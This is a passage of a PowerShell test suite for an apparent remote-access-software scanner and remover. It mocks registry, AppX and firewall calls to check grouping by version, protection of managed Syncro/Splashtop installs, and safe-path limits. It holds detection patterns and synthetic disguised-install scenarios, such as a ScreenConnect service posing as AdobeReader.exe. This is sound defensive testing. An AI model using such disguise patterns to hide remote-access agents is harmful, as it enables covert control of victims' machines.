            [pscustomobject]@{Name='Team Remote Desktop';AppID='YellowElephantProductions.TeamRemoteDesktop_p3e1zgp7z7szg!App'}
        )
    }
    try { Get-CompuTekAppxArtifacts } finally {
        Remove-Item Function:\Get-AppxPackage -Force -ErrorAction SilentlyContinue
        Remove-Item Function:\Get-StartApps -Force -ErrorAction SilentlyContinue
    }
})
Assert-True ($startAppFallbackArtifacts.Count -eq 2 -and @($startAppFallbackArtifacts | Where-Object {$_.ArtifactType -eq 'StartApp'}).Count -eq 2) 'Start registrations retain Store-delivered remote apps when package inventory returns no records'

$nonStoreFinding = & $scannerModule {
    param($testCatalog)
    $artifact = New-CompuTekArtifact @{ArtifactType='Service';Name='ScreenConnect Client Test';DisplayName='ScreenConnect Client Test'}
    $product = @($testCatalog.products | Where-Object {$_.id -eq 'screenconnect'})[0]
    ConvertTo-CompuTekFinding -Artifact $artifact -Match ([pscustomobject]@{Product=$product}) -Disposition 'KnownRemoteAccessSoftware' -Confidence 'High' -EvidenceText 'service:ScreenConnect*'
} $catalog
Assert-True ($nonStoreFinding.ProductId -eq 'screenconnect' -and @($nonStoreFinding.StoreProductIds).Count -eq 0) 'Analysis accepts ordinary catalog products that do not define an optional Store ID'

$storeFinding = & $scannerModule {
    param($testCatalog)
    $artifact = New-CompuTekArtifact @{ArtifactType='StartApp';Name='TeamViewer Remote';DisplayName='TeamViewer Remote';PackageName='TeamViewer.Remote'}
    $product = @($testCatalog.products | Where-Object {$_.id -eq 'teamviewer'})[0]
    ConvertTo-CompuTekFinding -Artifact $artifact -Match ([pscustomobject]@{Product=$product}) -Disposition 'KnownRemoteAccessSoftware' -Confidence 'High' -EvidenceText 'package:*TeamViewer*'
} $catalog
Assert-True (@($storeFinding.StoreProductIds) -contains 'XPDM17HK323C4X') 'Analysis retains the exact Store ID when the catalog product defines one'

$allCatalogFindings = @(& $scannerModule {
    param($testCatalog)
    foreach ($product in @($testCatalog.products)) {
        $artifact = New-CompuTekArtifact @{ArtifactType='Service';Name=('Synthetic ' + $product.id);DisplayName=('Synthetic ' + $product.name)}
        ConvertTo-CompuTekFinding -Artifact $artifact -Match ([pscustomobject]@{Product=$product}) -Disposition 'CatalogRegressionTest' -Confidence 'High' -EvidenceText 'synthetic'
    }
} $catalog)
Assert-True ($allCatalogFindings.Count -eq @($catalog.products).Count) 'Analysis materializes every catalog family under strict mode, including products without optional fields'

$remediationTokens = $null
$remediationErrors = $null
$remediationAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $repoRoot 'scripts\RemoteAccessScanAndRemove.ps1'),[ref]$remediationTokens,[ref]$remediationErrors)
foreach ($functionName in @('Invoke-OfficialUninstall','Get-CompuTekAttentionReason','Get-CandidateInstallerFiles','Test-FindingIsStandaloneInstallerEvidence','Get-DetectedInstallerFiles','Get-FindingScopePath','Test-FindingIsWindowsHostProcess','Test-FindingIsPassiveSupportEvidence','Get-FindingDetectedVersion','Test-FindingIsIndependentProductCopy','Test-CompuTekManagedInstallationEntry','Test-PathWithinVersionAnchor','New-RemovalCandidates','Split-CompuTekRemovalCandidates','Invoke-FullCandidateRemoval','Remove-CandidateAppxPackages','Get-CandidateFirewallRuleTargets','Remove-CandidateFirewallRules','Get-CandidateRemainingFirewallRules','Test-FindingBelongsToCandidate','Test-CandidateHasKeptProductPeer','ConvertTo-CompuTekCandidateSelection','Test-ProtectedRemediationPath','Test-CompuTekTemporaryPath')) {
    $functionAst = @($remediationAst.FindAll({param($node) $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq $functionName},$true))[0]
    Invoke-Expression $functionAst.Extent.Text
}
& {
    function Write-RemediationLog {}
    function Invoke-CompuTekUninstallCommand {
        param($Command)
        [pscustomobject]@{Success=($Command -eq 'test-uninstall');TimedOut=$false;RebootRequired=$false;ExitCode=0}
    }
    foreach ($id in 'awesun','deskroll','intune-remote-help','tsplus-support','superops','automox','netbird','tailscale','goto-resolve','komari-agent','net-monitor-employees','gorelo-rmm','goto-term','itarian-rmm','pdq-connect','pdq-deploy') {
        $product = $catalog.products | Where-Object {$_.id -eq $id}
        $label = if ($id -eq 'goto-resolve') {'LogMeIn Resolve'} else {$product.name}
        $record = New-TestEvidence @{ArtifactType='InstalledProgram';DisplayName=$label;RegistryPath="Test/$id";QuietUninstallString=' ';UninstallString='test-uninstall'}
        $hits = @(Find-CompuTekProductMatch -Evidence $record -Catalog $catalog)
        $result = Invoke-OfficialUninstall ([pscustomobject]@{Findings=@($record)})
        Assert-True ($hits.Count -eq 1 -and $hits[0].Product.id -eq $id -and $result.Success) "Unique $id match and mocked registered uninstall fallback"
    }
}

Assert-True (Test-CompuTekTemporaryPath -Path 'C:\Users\Victim\AppData\Local\Temp\AnyDesk.exe' -Roots @('C:\Users\Victim\AppData\Local\Temp')) 'Product cleanup recognizes a file below an approved temporary root'
Assert-True (-not (Test-CompuTekTemporaryPath -Path 'C:\Users\Victim\Downloads\AnyDesk.exe' -Roots @('C:\Users\Victim\AppData\Local\Temp'))) 'Product cleanup cannot expand from Temp into Downloads or another user folder'
Assert-True (-not (Test-CompuTekTemporaryPath -Path 'C:\Users\Victim\AppData\Local\Temp' -Roots @('C:\Users\Victim\AppData\Local\Temp'))) 'Product cleanup cannot delete an entire temporary root'
Assert-True ($remediationSource -match 'Remove-CandidateTemporaryArtifacts' -and $remediationSource -match 'TempCleanupEvidence' -and $remediationSource -match 'Get-CompuTekFileEvidence -Path \$file\.FullName -IncludeHash' -and $remediationSource -match 'Remove-Item -LiteralPath \$file\.FullName' -and $remediationSource -match 'AllowProductWideCleanup:\(-not \$sameProductKept\)') 'Approved removals delete only matching Temp installers after recording evidence and preserve version boundaries when another copy is kept'
$firewallCandidate = [pscustomobject]@{
    ProductIds=@('anydesk')
    Findings=@([pscustomobject]@{ArtifactType='File';Path='C:\Users\Victim\Downloads\AnyDesk.exe';SourcePath=$null})
}
$script:RemovedFirewallRules = @{}
function Get-NetFirewallRule {
    param($Name,$ErrorAction)
    $rules = @(
        [pscustomobject]@{Name='AnyDesk-In';DisplayName='AnyDesk inbound'},
        [pscustomobject]@{Name='Unrelated-In';DisplayName='Unrelated inbound'}
    )
    if ($Name) { return @($rules | Where-Object {$_.Name -eq $Name -and -not $script:RemovedFirewallRules.ContainsKey($_.Name)}) }
    return $rules
}
function Get-NetFirewallApplicationFilter {
    param($AssociatedNetFirewallRule,$ErrorAction)
    if ($AssociatedNetFirewallRule.Name -eq 'AnyDesk-In') { return [pscustomobject]@{Program='C:\Users\Victim\Downloads\AnyDesk.exe'} }
    return [pscustomobject]@{Program='C:\Program Files\Unrelated\unrelated.exe'}
}
function Remove-NetFirewallRule { param($InputObject,$Confirm,$ErrorAction) $script:RemovedFirewallRules[$InputObject.Name]=$true }
function Write-RemediationLog { param($Message,$Color) }
try {
    $firewallTargets = @(Get-CandidateFirewallRuleTargets -Candidate $firewallCandidate)
    Remove-CandidateFirewallRules -Candidate $firewallCandidate
    $remainingFirewallTargets = @(Get-CandidateRemainingFirewallRules $firewallCandidate)
    Assert-True ($firewallTargets.Count -eq 1 -and $firewallTargets[0].RuleName -eq 'AnyDesk-In' -and $script:RemovedFirewallRules.ContainsKey('AnyDesk-In') -and -not $script:RemovedFirewallRules.ContainsKey('Unrelated-In') -and $remainingFirewallTargets.Count -eq 0) 'Firewall cleanup removes and verifies only a rule tied to the technician-selected executable'
} finally {
    Remove-Item Function:\Get-NetFirewallRule,Function:\Get-NetFirewallApplicationFilter,Function:\Remove-NetFirewallRule,Function:\Write-RemediationLog -Force -ErrorAction SilentlyContinue
}
$sampleAttentionReason = Get-CompuTekAttentionReason -Items @([pscustomobject]@{
    ProductName = 'AnyDesk'
    Status = 'RemovalIncomplete'
    RemainingFindings = 2
    Locations = @('C:\Users\User\AppData\Local\Temp\AnyDeskUninst5850.exe')
    StartupItems = @()
})
Assert-True ($sampleAttentionReason -match 'AnyDesk' -and $sampleAttentionReason -match '2 matching finding' -and $sampleAttentionReason -match [regex]::Escape('C:\Users\User\AppData\Local\Temp\AnyDeskUninst5850.exe') -and $sampleAttentionReason -match 'Reboot') 'Attention reason names the remaining product, count, location, and safe next step'
$sampleScanFailureReason = Get-CompuTekAttentionReason -VerificationErrors @('Scheduled-task collection failed')
Assert-True ($sampleScanFailureReason -match 'Scheduled-task collection failed' -and $sampleScanFailureReason -match 'could not verify a clean result') 'Attention reason explains the collector problem when verification could not complete'
$caseRoot = 'Z:\CompuTekTest\Case'
$quarantineRoot = 'Z:\CompuTekTest\Quarantine'
$approvedManagedIdentity = [pscustomobject]@{
    SyncroApproved=$true;SplashtopLinked=$true;MatchMethod='Synthetic approved per-installation identity'
    SyncroInstallRoots=@('C:\ProgramData\Syncro','C:\Program Files\RepairTech\Syncro','C:\Program Files\RepairTech\LiveAgent')
    SplashtopInstallRoots=@('C:\Program Files (x86)\Splashtop\Splashtop Remote\Server')
}
$unapprovedManagedIdentity = [pscustomobject]@{SyncroApproved=$false;SplashtopLinked=$false;MatchMethod='No approved Syncro shop identity match';SyncroInstallRoots=@();SplashtopInstallRoots=@()}

$syntheticShopSubdomain = 'computek-test-shop'
$identitySha = [Security.Cryptography.SHA256]::Create()
try { $syntheticShopHash = ([BitConverter]::ToString($identitySha.ComputeHash([Text.Encoding]::UTF8.GetBytes($syntheticShopSubdomain)))).Replace('-','') } finally { $identitySha.Dispose() }
$syntheticIdentityCatalog = [pscustomobject]@{
    managedIdentities = [pscustomobject]@{
        syncro = [pscustomobject]@{shopSubdomainSha256=@($syntheticShopHash)}
    }
}
$matchingManagedIdentity = & $scannerModule {
    param($syntheticIdentityCatalog,$syntheticShopSubdomain)
    function Get-ItemProperty {
        param($LiteralPath,$ErrorAction)
        if ($LiteralPath -match 'RepairTech\\Syncro$') {
            return [pscustomobject]@{shop_subdomain=$syntheticShopSubdomain;InstallLocation='C:\Program Files\RepairTech\Syncro';SplashtopState='{"Enabled":true,"RmmCode":"SYNTHETIC-CODE-A"}'}
        }
        if ($LiteralPath -match 'Splashtop Remote Server$') { return [pscustomobject]@{RmmCode='SYNTHETIC-CODE-A';InstallPath='C:\Program Files (x86)\Splashtop\Splashtop Remote\Server'} }
        if ($LiteralPath -match 'Services\\SplashtopRemoteService$') { return [pscustomobject]@{ImagePath='"C:\Program Files (x86)\Splashtop\Splashtop Remote\Server\SRService.exe"'} }
        throw 'Synthetic registry path not found'
    }
    try { Get-CompuTekManagedIdentityStatus -Catalog $syntheticIdentityCatalog } finally { Remove-Item Function:\Get-ItemProperty -Force -ErrorAction SilentlyContinue }
} $syntheticIdentityCatalog $syntheticShopSubdomain
Assert-True ($matchingManagedIdentity.SyncroApproved -and $matchingManagedIdentity.SplashtopLinked -and $matchingManagedIdentity.MatchMethod -notmatch 'SYNTHETIC-CODE') 'Splashtop is managed only when its live RMM code exactly matches enabled Syncro state, without returning the code'

$mismatchedManagedIdentity = & $scannerModule {
    param($syntheticIdentityCatalog,$syntheticShopSubdomain)
    function Get-ItemProperty {
        param($LiteralPath,$ErrorAction)
        if ($LiteralPath -match 'RepairTech\\Syncro$') {
            return [pscustomobject]@{shop_subdomain=$syntheticShopSubdomain;SplashtopState='{"Enabled":true,"RmmCode":"SYNTHETIC-CODE-A"}'}
        }
        if ($LiteralPath -match 'Splashtop Remote Server$') { return [pscustomobject]@{RmmCode='SYNTHETIC-CODE-B'} }
        throw 'Synthetic registry path not found'
    }
    try { Get-CompuTekManagedIdentityStatus -Catalog $syntheticIdentityCatalog } finally { Remove-Item Function:\Get-ItemProperty -Force -ErrorAction SilentlyContinue }
} $syntheticIdentityCatalog $syntheticShopSubdomain
Assert-True ($mismatchedManagedIdentity.SyncroApproved -and -not $mismatchedManagedIdentity.SplashtopLinked) 'A different Splashtop RMM code remains a separate technician finding even on a CompuTek-managed PC'

$disabledManagedIdentity = & $scannerModule {
    param($syntheticIdentityCatalog,$syntheticShopSubdomain)
    function Get-ItemProperty {
        param($LiteralPath,$ErrorAction)
        if ($LiteralPath -match 'RepairTech\\Syncro$') {
            return [pscustomobject]@{shop_subdomain=$syntheticShopSubdomain;SplashtopState='{"Enabled":false,"RmmCode":"SYNTHETIC-CODE-A"}'}
        }
        if ($LiteralPath -match 'Splashtop Remote Server$') { return [pscustomobject]@{RmmCode='SYNTHETIC-CODE-A';InstallPath='C:\Program Files (x86)\Splashtop\Splashtop Remote\Server'} }
        if ($LiteralPath -match 'Services\\SplashtopRemoteService$') { return [pscustomobject]@{ImagePath='"C:\Program Files (x86)\Splashtop\Splashtop Remote\Server\SRService.exe"'} }
        throw 'Synthetic registry path not found'
    }
    try { Get-CompuTekManagedIdentityStatus -Catalog $syntheticIdentityCatalog } finally { Remove-Item Function:\Get-ItemProperty -Force -ErrorAction SilentlyContinue }
} $syntheticIdentityCatalog $syntheticShopSubdomain
Assert-True ($disabledManagedIdentity.SyncroApproved -and -not $disabledManagedIdentity.SplashtopLinked) 'A matching code is not enough when Syncro reports Splashtop disabled'
Assert-True (Test-ProtectedRemediationPath -Path 'C:\Program Files\Common Files\Microsoft Shared' -Directory) 'Shared Common Files trees cannot be quarantined as a product folder'
Assert-True (Test-ProtectedRemediationPath -Path 'C:\ProgramData\Microsoft\Windows' -Directory) 'Microsoft ProgramData trees cannot be quarantined as a product folder'
Assert-True (Test-ProtectedRemediationPath -Path 'C:\Users\Victim\Downloads' -Directory) 'A whole user Downloads folder cannot be quarantined'
Assert-True (Test-ProtectedRemediationPath -Path 'C:\Users\Victim' -Directory) 'A whole user profile cannot be quarantined'
Assert-True (-not (Test-ProtectedRemediationPath -Path 'C:\Program Files\RemoteVendor\Agent' -Directory)) 'A vendor-specific program directory remains eligible after technician-approved removal'
Assert-True (-not (Test-ProtectedRemediationPath -Path 'C:\Users\Victim\AppData\Roaming\RemoteVendor' -Directory)) 'A vendor-specific AppData directory remains eligible after technician-approved removal'
$msiHostFinding = [pscustomobject]@{ProductId='screenconnect';Category='remote-support';ArtifactType='InstalledProgram';Path='MsiExec.exe';InstallLocation=$null}
Assert-True ($null -eq (Get-FindingScopePath $msiHostFinding)) 'A bare MSI host name cannot become a fake ProgramData engine location'
$legitimateInstall = [pscustomobject]@{ProductId='screenconnect';ProductName='ScreenConnect / ConnectWise Control';Category='remote-support';ArtifactType='InstalledProgram';Name='Company Support';Path='C:\Program Files\ScreenConnect';InstallLocation='C:\Program Files\ScreenConnect';RegistryPath='HKLM:\Software\Uninstall\CompanySupport';PackageFullName=$null;DisplayVersion='24.1.0';FileVersion=$null}
$legitimateService = [pscustomobject]@{ProductId='screenconnect';ProductName='ScreenConnect / ConnectWise Control';Category='remote-support';ArtifactType='Service';Name='ScreenConnect Client Company';Path='C:\Program Files\ScreenConnect\Client\ScreenConnect.ClientService.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='24.1.0.123'}
$hiddenService = [pscustomobject]@{ProductId='screenconnect';ProductName='ScreenConnect / ConnectWise Control';Category='remote-support';ArtifactType='Service';Name='ScreenConnect Client Hidden';Path='C:\Users\Victim\AppData\Roaming\Adobe\AdobeReader.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='23.9.0'}
$hiddenGuardian = [pscustomobject]@{ProductId='screenconnect';ProductName='ScreenConnect / ConnectWise Control';Category='remote-support';ArtifactType='Service';Name='ScreenConnect Client Hidden Guardian';Path='C:\ProgramData\HiddenSupport\Guardian.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='23.9.0'}
$secondHiddenService = [pscustomobject]@{ProductId='screenconnect';ProductName='ScreenConnect / ConnectWise Control';Category='remote-support';ArtifactType='Service';Name='ScreenConnect Client Second Hidden';Path='C:\Users\Victim\AppData\Local\Support\Client.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='22.8.0'}
$scopes = @(New-RemovalCandidates @($legitimateInstall,$legitimateService,$hiddenService,$hiddenGuardian,$secondHiddenService))
Assert-True ($scopes.Count -eq 3) 'Three detected ScreenConnect versions remain three separate technician decisions'
Assert-True (@($scopes | Where-Object {$_.DetectedVersion -eq '24.1.0'}).Findings.Count -eq 2) 'Installed program and service for the same ScreenConnect version are grouped together'
Assert-True (@($scopes | Where-Object {$_.DetectedVersion -eq '23.9.0'}).Locations.Count -eq 2) 'Protecting copies of the same ScreenConnect version across locations are grouped together'
Assert-True (@($scopes | Where-Object {$_.DetectedVersion -eq '22.8.0'}).Count -eq 1) 'A different hidden ScreenConnect version stays independently removable'
$version24Candidate = @($scopes | Where-Object {$_.DetectedVersion -eq '24.1.0'})[0]
Assert-True (Test-FindingBelongsToCandidate -Finding $legitimateService -Candidate $version24Candidate) 'Verification keeps an anchored component build with its installed product version'
$differentVersionSameName = [pscustomobject]@{ProductId='screenconnect';Category='remote-support';ArtifactType='Service';Name='ScreenConnect Client Company';Path='C:\Program Files\ScreenConnect\Client\ScreenConnect.ClientService.exe';InstallLocation=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='23.9.0'}
Assert-True (-not (Test-FindingBelongsToCandidate -Finding $differentVersionSameName -Candidate $version24Candidate)) 'Verification does not confuse a remaining different version with the version that was removed'

$teamViewerStartFinding = [pscustomobject]@{ProductId='teamviewer';ProductName='TeamViewer';Category='remote-support';ArtifactType='StartApp';Name='TeamViewer Remote';Path=$null;InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null;StoreProductIds=@('XPDM17HK323C4X')}
$teamViewerStartCandidate = @(New-RemovalCandidates @($teamViewerStartFinding))[0]
$teamViewerAppxRemaining = [pscustomobject]@{ProductId='teamviewer';ProductName='TeamViewer';Category='remote-support';ArtifactType='AppxPackage';Name='TeamViewer.Remote';Path='C:\Program Files\WindowsApps\TeamViewer.Remote_15.0.0.0_x64';InstallLocation=$null;RegistryPath=$null;PackageFullName='TeamViewer.Remote_15.0.0.0_x64__publisher';DisplayVersion='15.0.0.0';FileVersion=$null;StoreProductIds=@('XPDM17HK323C4X')}
Assert-True (Test-FindingBelongsToCandidate -Finding $teamViewerAppxRemaining -Candidate $teamViewerStartCandidate) 'A Store app first seen through Start remains tied to the candidate when verification sees it through AppX'

$teamViewerAppxCandidate = @(New-RemovalCandidates @($teamViewerAppxRemaining))[0]
$teamViewerStartRemaining = [pscustomobject]@{ProductId='teamviewer';ProductName='TeamViewer';Category='remote-support';ArtifactType='StartApp';Name='TeamViewer Remote';Path=$null;InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null;StoreProductIds=@('XPDM17HK323C4X')}
Assert-True (Test-FindingBelongsToCandidate -Finding $teamViewerStartRemaining -Candidate $teamViewerAppxCandidate) 'A Store app first seen through AppX cannot be falsely verified removed when only its Start registration remains'
$teamViewerDifferentAppxVersion = $teamViewerAppxRemaining.PSObject.Copy()
$teamViewerDifferentAppxVersion.DisplayVersion = '16.0.0.0'
$teamViewerDifferentAppxVersion.PackageFullName = 'TeamViewer.Remote_16.0.0.0_x64__publisher'
Assert-True (-not (Test-FindingBelongsToCandidate -Finding $teamViewerDifferentAppxVersion -Candidate $teamViewerAppxCandidate)) 'A versioned Store finding still distinguishes a separately installed version'

$sameProductOtherVersion = $teamViewerAppxCandidate.PSObject.Copy()
$sameProductOtherVersion.Id = 'teamviewer-2'
$sameProductOtherVersion.DetectedVersion = '16.0.0.0'
$teamViewerAppxCandidate.Id = 'teamviewer-1'
$storeDecisions = @{'teamviewer-1'='Remove';'teamviewer-2'='KeepApproved'}
Assert-True (Test-CandidateHasKeptProductPeer -Candidate $teamViewerAppxCandidate -AllCandidates @($teamViewerAppxCandidate,$sameProductOtherVersion) -DecisionById $storeDecisions) 'A kept version prevents product-wide Store fallback for the selected version'

$appxRemovalCandidate = [pscustomobject]@{Findings=@([pscustomobject]@{PackageFullName='TeamViewer.Remote_15.0.0.0_x64__publisher';PackageName='TeamViewer.Remote'})}
$successfulAppxResult = & {
    function Write-RemediationLog { param($Message,$Color) }
    function Remove-AppxPackage { param($Package,[switch]$AllUsers) }
    function Get-AppxProvisionedPackage { param([switch]$Online); return @() }
    Remove-CandidateAppxPackages -Candidate $appxRemovalCandidate
}
Assert-True ($successfulAppxResult.Attempted -and $successfulAppxResult.Success) 'Successful Windows package removal suppresses unnecessary Store-ID fallback'
$failedAppxResult = & {
    function Write-RemediationLog { param($Message,$Color) }
    function Remove-AppxPackage { param($Package,[switch]$AllUsers); throw 'synthetic removal failure' }
    function Get-AppxProvisionedPackage { param([switch]$Online); return @() }
    Remove-CandidateAppxPackages -Candidate $appxRemovalCandidate
}
Assert-True ($failedAppxResult.Attempted -and -not $failedAppxResult.Success) 'A failed Windows package removal is surfaced so exact Store-ID fallback can run'

$syncroService = [pscustomobject]@{ProductId='syncro';ProductName='SyncroMSP Agent';Category='rmm';ArtifactType='Service';Name='Syncro';Path='C:\ProgramData\Syncro\bin\Syncro.Service.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='1.0.73.16374';ServiceState='Running'}
$syncroLive = [pscustomobject]@{ProductId='syncro';ProductName='SyncroMSP Agent';Category='rmm';ArtifactType='Process';Name='Syncro Live';Path='C:\Program Files\RepairTech\LiveAgent\SyncroLive.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='1.0.29.18406'}
$syncroInstall = [pscustomobject]@{ProductId='syncro';ProductName='SyncroMSP Agent';Category='rmm';ArtifactType='InstalledProgram';Name='Syncro';Path='C:\Program Files\RepairTech\Syncro';InstallLocation='C:\Program Files\RepairTech\Syncro';RegistryPath='HKLM:\Software\Uninstall\Syncro';PackageFullName=$null;DisplayVersion='1.0.203.18518';FileVersion=$null}
$syncroScopes = @(New-RemovalCandidates @($syncroService,$syncroLive,$syncroInstall) -ManagedIdentityStatus $approvedManagedIdentity)
Assert-True ($syncroScopes.Count -eq 1 -and $syncroScopes[0].IsManagedSuite -and $syncroScopes[0].DetectedVersion -eq '1.0.203.18518' -and $syncroScopes[0].Locations.Count -eq 3) 'Different Syncro component build numbers are shown once as the managed suite'

$splashtopInstall = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='InstalledProgram';Name='Splashtop Streamer';Path='C:\Program Files (x86)\Splashtop\Splashtop Remote';InstallLocation='C:\Program Files (x86)\Splashtop\Splashtop Remote';RegistryPath='HKLM:\Software\Uninstall\Splashtop';PackageFullName=$null;DisplayVersion='3.8.4.1';FileVersion=$null}
$splashtopService = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='Service';Name='SplashtopRemoteService';Path='C:\Program Files (x86)\Splashtop\Splashtop Remote\Server\SRService.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='3.82.2.9';ServiceState='Running'}
$syncroDownloadedInstaller = [pscustomobject]@{ProductId='syncro';ProductName='SyncroMSP Agent';Category='rmm';ArtifactType='File';Name='SyncroSetup.exe';Path='C:\Users\Tech\Downloads\SyncroSetup.exe';SourcePath=$null;InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='1.0.203.18518'}
$managedScopes = @(New-RemovalCandidates @($syncroService,$syncroLive,$syncroInstall,$splashtopInstall,$splashtopService,$syncroDownloadedInstaller) -ManagedIdentityStatus $approvedManagedIdentity)
Assert-True ($managedScopes.Count -eq 1 -and @($managedScopes | Where-Object {$_.IsManagedSuite -and @($_.ProductIds).Count -eq 2 -and $_.Findings.Count -eq 5}).Count -eq 1) 'Only the active per-installation Syncro and linked Splashtop components enter the protected managed item'
$protectedManagedScope = @($managedScopes | Where-Object {$_.IsManagedSuite})[0]
Assert-True ($syncroDownloadedInstaller.InstallerOnly -and @(Get-DetectedInstallerFiles @($syncroDownloadedInstaller)).Count -eq 1) 'A downloaded Syncro installer is reported separately and is never treated as an installed agent'
Assert-True (Test-FindingBelongsToCandidate -Finding $splashtopService -Candidate $protectedManagedScope) 'Protected managed-suite evidence includes only its linked Splashtop installation'
$managedOnlySets = Split-CompuTekRemovalCandidates -Candidates $managedScopes
Assert-True (@($managedOnlySets.Protected).Count -eq 1 -and @($managedOnlySets.Review).Count -eq 0) 'The verified installation receives no removal number and a downloaded installer is not a removal candidate'
$splashtopRmmInstall = $splashtopInstall.PSObject.Copy()
$splashtopRmmInstall.Name = 'Splashtop for RMM'
$splashtopRmmInstall.DisplayVersion = '3.8.202.0'
$splashtopRmmInstall.RegistryPath = 'HKLM:\Software\Uninstall\Splashtop for RMM'
$splashtopStartStreamer = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='StartApp';Name='Splashtop Streamer';Path=$null;InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null}
$splashtopStartRmm = $splashtopStartStreamer.PSObject.Copy(); $splashtopStartRmm.Name = 'Splashtop for RMM'
$splashtopShortcut = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='File';Name='Splashtop Streamer.lnk';Path='C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Splashtop Remote\Splashtop Streamer.lnk';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion=$null}
$splashtopSharedDll = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='File';Name='stevt_srs.dll';Path='C:\ProgramData\Splashtop\Common\Event\stevt_srs.dll';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='1.0.0.1'}
$splashtopStreamerInstaller = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='File';Name='Splashtop_Streamer_Win_INSTALLER_v3.8.2.0.exe';Path='C:\Users\Tech\Downloads\Splashtop_Streamer_Win_INSTALLER_v3.8.2.0.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='3.82.0.48'}
$splashtopRmmInstaller = $splashtopStreamerInstaller.PSObject.Copy(); $splashtopRmmInstaller.Name = 'Splashtop_RMM_Win_INSTALLER_v3.8.2.2.exe'; $splashtopRmmInstaller.Path = 'C:\Users\Tech\Downloads\Splashtop_RMM_Win_INSTALLER_v3.8.2.2.exe'; $splashtopRmmInstaller.FileVersion = '3.82.2.9'
$splashtopFieldEvidence = @($syncroService,$syncroLive,$syncroInstall,$splashtopInstall,$splashtopRmmInstall,$splashtopService,$splashtopStartStreamer,$splashtopStartRmm,$splashtopShortcut,$splashtopSharedDll,$splashtopStreamerInstaller,$splashtopRmmInstaller)
$splashtopFieldScopes = @(New-RemovalCandidates $splashtopFieldEvidence -ManagedIdentityStatus $approvedManagedIdentity)
$splashtopInstallerFiles = @(Get-DetectedInstallerFiles $splashtopFieldEvidence)
Assert-True ($splashtopFieldScopes.Count -eq 1 -and $splashtopFieldScopes[0].IsManagedSuite -and @($splashtopFieldScopes[0].Findings | Where-Object {$_.ProductId -eq 'splashtop' -and $_.ArtifactType -eq 'InstalledProgram'}).Count -eq 2) 'Two installed Splashtop roles remain one protected CompuTek suite instead of six false versions'
Assert-True ($splashtopInstallerFiles.Count -eq 2 -and $splashtopStartStreamer.SupportingOnly -and $splashtopShortcut.SupportingOnly -and $splashtopSharedDll.SupportingOnly) 'Splashtop Start entries, shortcuts, shared DLLs, and downloaded installers do not become installed-agent choices'
$managedRemovalRejected = $false
try { Invoke-FullCandidateRemoval -Candidate $protectedManagedScope } catch { $managedRemovalRejected = ($_.Exception.Message -match 'Protected CompuTek managed access') }
Assert-True $managedRemovalRejected 'The removal engine rejects a protected managed candidate even if another code path passes it one'
$standaloneSplashtop = @(New-RemovalCandidates @($splashtopInstall,$splashtopService) -ManagedIdentityStatus $unapprovedManagedIdentity)
Assert-True ($standaloneSplashtop.Count -eq 1 -and -not $standaloneSplashtop[0].IsManagedSuite) 'Standalone Splashtop remains a normal review finding when no Syncro primary agent is present'
$hiddenSplashtop = [pscustomobject]@{ProductId='splashtop';ProductName='Splashtop Streamer / SOS';Category='remote-support';ArtifactType='Service';Name='HiddenSupport';Path='C:\Users\Victim\AppData\Roaming\Support\SRService.exe';InstallLocation=$null;RegistryPath=$null;PackageFullName=$null;DisplayVersion=$null;FileVersion='9.9.9'}
$managedWithHidden = @(New-RemovalCandidates @($syncroService,$syncroLive,$syncroInstall,$splashtopInstall,$splashtopService,$hiddenSplashtop) -ManagedIdentityStatus $approvedManagedIdentity)
Assert-True ($managedWithHidden.Count -eq 2 -and @($managedWithHidden | Where-Object {$_.IsManagedSuite}).Count -eq 1 -and @($managedWithHidden | Where-Object {-not $_.IsManagedSuite -and $_.Findings.Path -contains $hiddenSplashtop.Path}).Count -eq 1) 'A hidden user-profile Splashtop copy stays separately flagged beside the standard managed suite'
$managedWithHiddenSets = Split-CompuTekRemovalCandidates -Candidates $managedWithHidden
Assert-True (@($managedWithHiddenSets.Protected).Count -eq 1 -and @($managedWithHiddenSets.Review).Count -eq 1 -and $managedWithHiddenSets.Review[0].Index -eq 1 -and -not $managedWithHiddenSets.Review[0].IsManagedSuite) 'Only the separate unverified Splashtop copy receives technician review number 1'

